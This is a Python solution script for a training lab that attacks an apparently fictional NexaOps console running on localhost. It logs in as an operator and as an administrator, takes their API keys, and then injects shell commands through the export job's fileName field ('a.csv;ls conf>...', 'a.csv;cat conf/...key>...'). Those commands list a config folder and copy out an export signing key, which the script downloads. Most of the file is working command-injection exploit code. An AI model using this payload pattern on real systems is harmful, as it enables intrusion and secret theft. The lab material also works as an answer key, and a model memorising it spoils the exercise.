#!/usr/bin/env python3
"""Lab 60 solution: an administrator's export job whose file name writes a second file.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and as the administrator dana.whitfield (each with its own cookie jar) and copies both API
keys from My account. The operator's key is refused by the ops console's export jobs; the administrator's key
creates them. createExportJob only answers with a job id and a status, but its fileName is pasted after the > of a
BusyBox ash command line: a ; starts a second command whose own > writes into the export folder, and the
Automation API serves that folder (GET /api/v2/exports/{file}). First the conf folder's listing, then the export
signing key. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
OPERATOR, ADMIN = "marcus.chen", "dana.whitfield"
CREATE = "mutation($i: ExportJobInput!) { createExportJob(input: $i) { id status } }"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser (a cookie jar per user) and copy the key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def graphql(base: str, key: str, query: str, variables: dict | None = None):
    """POST /graphql. Returns (data, first error message or None)."""
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    request = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                     headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            reply = json.loads(response.read())
    except urllib.error.HTTPError as exc:
        reply = json.loads(exc.read() or b"{}")
    errors = reply.get("errors") or ([reply["error"]] if isinstance(reply.get("error"), dict) else [])
    return reply.get("data"), (errors[0].get("message") if errors else None)


def download(base: str, key: str, name: str):
    """GET /api/v2/exports/{file} (Automation API). Returns (status, text)."""
    request = urllib.request.Request(f"{base}/api/v2/exports/{urllib.parse.quote(name)}",
                                     headers={"Authorization": f"Bearer {key}"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")

    # 1. The export jobs are in the console's schema, but the operator's key is refused.
    operator = api_key(base, OPERATOR)
    print(f"[+] API key of {OPERATOR} copied from My account")
    _, refused = graphql(base, operator, "{ exportJobs { id } }")
    print(f"[+] exportJobs as the operator: {refused}")

    # 2. The administrator's key, from the administrator's own My account page.
    admin = api_key(base, ADMIN)
    print(f"[+] API key of {ADMIN} copied from My account")
    data, error = graphql(base, admin, "{ exportJobs { id fileName status download } }")
    if error:
        fail(f"exportJobs refused: {error}")
    jobs = data["exportJobs"]
    print(f"[+] {len(jobs)} export jobs, e.g. {jobs[-1]['id']} {jobs[-1]['fileName']} → {jobs[-1]['download']}")

    def export(file_name: str) -> dict:
        data, error = graphql(base, admin, CREATE, {"i": {"format": "CSV", "fileName": file_name}})
        if error:
            fail(f"export job refused: {error}")
        return data["createExportJob"]

    # 3. A normal job: only an id and a status come back; the file is on the Automation API.
    job = export("audit-review.csv")
    status, text = download(base, admin, "audit-review.csv")
    if status != 200:
        fail(f"download refused ({status}): {text[:200]}")
    print(f"[+] {job['id']} {job['status']}; GET /api/v2/exports/audit-review.csv → {text.splitlines()[0]!r} …")

    # 4. The file name follows a > in a shell command line: ; starts a second command with its own > .
    job = export("a.csv;ls conf>exports/conf-listing.csv")
    status, text = download(base, admin, "conf-listing.csv")
    if status != 200:
        fail(f"the second command wrote nothing ({job['id']} {job['status']}, download {status})")
    names = text.split()
    print(f"[+] {job['id']} {job['status']}; conf holds: {' '.join(names)}")
    key_file = next((name for name in names if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")

    # 5. Write the key file into the export folder and download it.
    job = export(f"a.csv;cat conf/{key_file}>exports/signing.csv")
    status, text = download(base, admin, "signing.csv")
    match = re.search(r"exs-[0-9a-f]{24}", text) if status == 200 else None
    if match is None:
        fail(f"no key in the export ({job['id']} {job['status']}, download {status}: {text[:120]!r})")
    print(f"[+] export signing key: {match.group(0)}")


if __name__ == "__main__":
    main()
